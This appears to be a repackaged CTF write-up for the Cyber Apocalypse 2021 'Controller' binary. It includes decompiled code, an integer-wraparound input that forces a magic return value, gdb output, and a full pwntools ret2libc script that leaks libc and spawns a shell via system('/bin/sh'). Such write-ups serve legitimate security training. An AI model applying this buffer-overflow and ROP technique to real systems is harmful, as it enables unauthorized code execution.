# Controller

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-54C79EA5897D73BD`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/controller/README.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/controller/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for Controller.

## Concept

Running file and checksec we will get to see that the given binary is x86_64 binary and has every usual protection is off except the NX stack and Full RELRO meaning no GOT overwrite or any of the destructor routing overwrite. Opening the binary in the IDA, the main function was calling the calculator function, checking the calculator function, we could see:- We have a buffee overflow vulnerability because of the %s specifier of the scanf but in order to call i, we have to make the function calc return the 65338 possibly from the operation it does. Checking the function calc:- So, this function is used to do operations like additio, substraction, multiplication and division, also the 2 number

## Objective

Reproduce the documented solution for Controller and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

gdb, checksec, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ❯ file controller
controller: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=e5746004163bf77994992a4c4e3c04565a7ad5d6, not stripped
❯ checksec controller
[*] '/home/d4mianwayne/Pwning/CTFs/ApocalypseCTF/controller'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
__int64 __fastcall calculator(__int64 a1)
{
  __int64 result; // rax
  char v2[28]; // [rsp+0h] [rbp-20h] BYREF
  int v3; // [rsp+1Ch] [rbp-4h]

  v3 = calc();
  if ( v3 != 65338 )
    return calculator(a1);
  printstr("Something odd happened!\nDo you want to report the problem?\n> ");
  __isoc99_scanf("%s", v2);
  if ( v2[0] == 121 || v2[0] == 89 )
    result = printstr("Problem reported!\n");
  else
    result = printstr("Problem ingored\n");
  return result;
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
__int64 calc()
{
  unsigned __int16 v0; // ax
  unsigned int v2; // [rsp+0h] [rbp-10h] BYREF
  unsigned int v3; // [rsp+4h] [rbp-Ch] BYREF
  int v4; // [rsp+8h] [rbp-8h]
  unsigned int v5; // [rsp+Ch] [rbp-4h]

  printstr("Insert the amount of 2 different types of recources: ");
  __isoc99_scanf("%d %d", &v3, &v2);
  v4 = menu();
  if ( (int)v3 > 69 || (int)v2 > 69 )
  {
    printstr("We cannot use these many resources at once!\n");
    exit(105);
  }
  if ( v4 == 2 )
  {
    v5 = sub(v3, v2);
    printf("%d - %d = %d\n", v3, v2, v5);
  }
  else if ( v4 > 2 )
  {
    if ( v4 == 3 )
    {
      v0 = mult(v3, v2);
      v5 = v0;
      printf("%d * %d = %d\n", v3, v2, v0);
    }
    else
    {
      if ( v4 != 4 )
        goto LABEL_15;
      v5 = (int)divi(v3, v2);
      printf("%d / %d = %d\n", v3, v2, v5);
    }
  }
  else
  {
    if ( v4 != 1 )
    {
LABEL_15:
      printstr("Invalid operation, exiting..\n");
      return v5;
    }
    v5 = add(v3, v2);
    printf("%d + %d = %d\n", v3, v2, v5);
  }
  return v5;
}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** >>> 4295032634 - 4294967295 - 1
65338

[..snip..]
p.sendlineafter(": ", "0 -4295032634")
p.sendlineafter("> ", "2")

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** gef➤  b *calculator + 16
Breakpoint 1 at 0x401076
gef➤  
gef➤  r
Starting program: /home/d4mianwayne/Pwning/CTFs/ApocalypseCTF/controller 

👾 Control Room 👾

Insert the amount of 2 different types of recources: 0 -4295032634
Choose operation:

1. ➕

2. ➖

3. ❌

4. ➗

> 2
0 - -65338 = 65338

Breakpoint 1, 0x0000000000401076 in calculator ()

[..snip..]

     0x40106a    sub    rsp, 0x20
     0x40106e    call   0x400f01 
     0x401073   mov    DWORD PTR [rbp-0x4], eax
 →   0x401076   cmp    DWORD PTR [rbp-0x4], 0xff3a
     0x40107d   jne    0x4010f1 
     0x40107f   lea    rdi, [rip+0x322]        # 0x4013a8
     0x401086   call   0x400dcd 
     0x40108b   lea    rax, [rbp-0x20]
     0x40108f   mov    rsi, rax
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────── threads ────
[#0] Id 1, Name: "controller", stopped 0x401076 in calculator (), reason: BREAKPOINT
─────────────────

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```py
pop_rdi = 0x00000000004011d3

payload = b"A"*40
payload += p64(pop_rdi)
payload += p64(elf.got['puts'])
payload += p64(elf.plt['puts'])
payload += p64(elf.symbols['main'])

p.sendlineafter("> ", payload)
p.recvuntil("d\n")
libc.address = u64(p.recv(6).ljust(8, b"\x00")) - libc.symbols['puts']
log.info(f"LIBC:   {hex(libc.address)}")

# Recalling the main, and again triggering the `calc` to return the 65338 as result

p.sendlineafter(": ", "0 -4295032634")
p.sendlineafter("> ", "2")
sleep(1)

payload = b"A"*40
payload += p64(0x0000000000400606)
payload += p64(pop_rdi)
payload += p64(next(libc.search(b"/bin/sh\x00")))
payload += p64(libc.symbols['system'])

p.sendlineafter("> ", payload)
p.interactive()
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/controller/README.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/controller/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
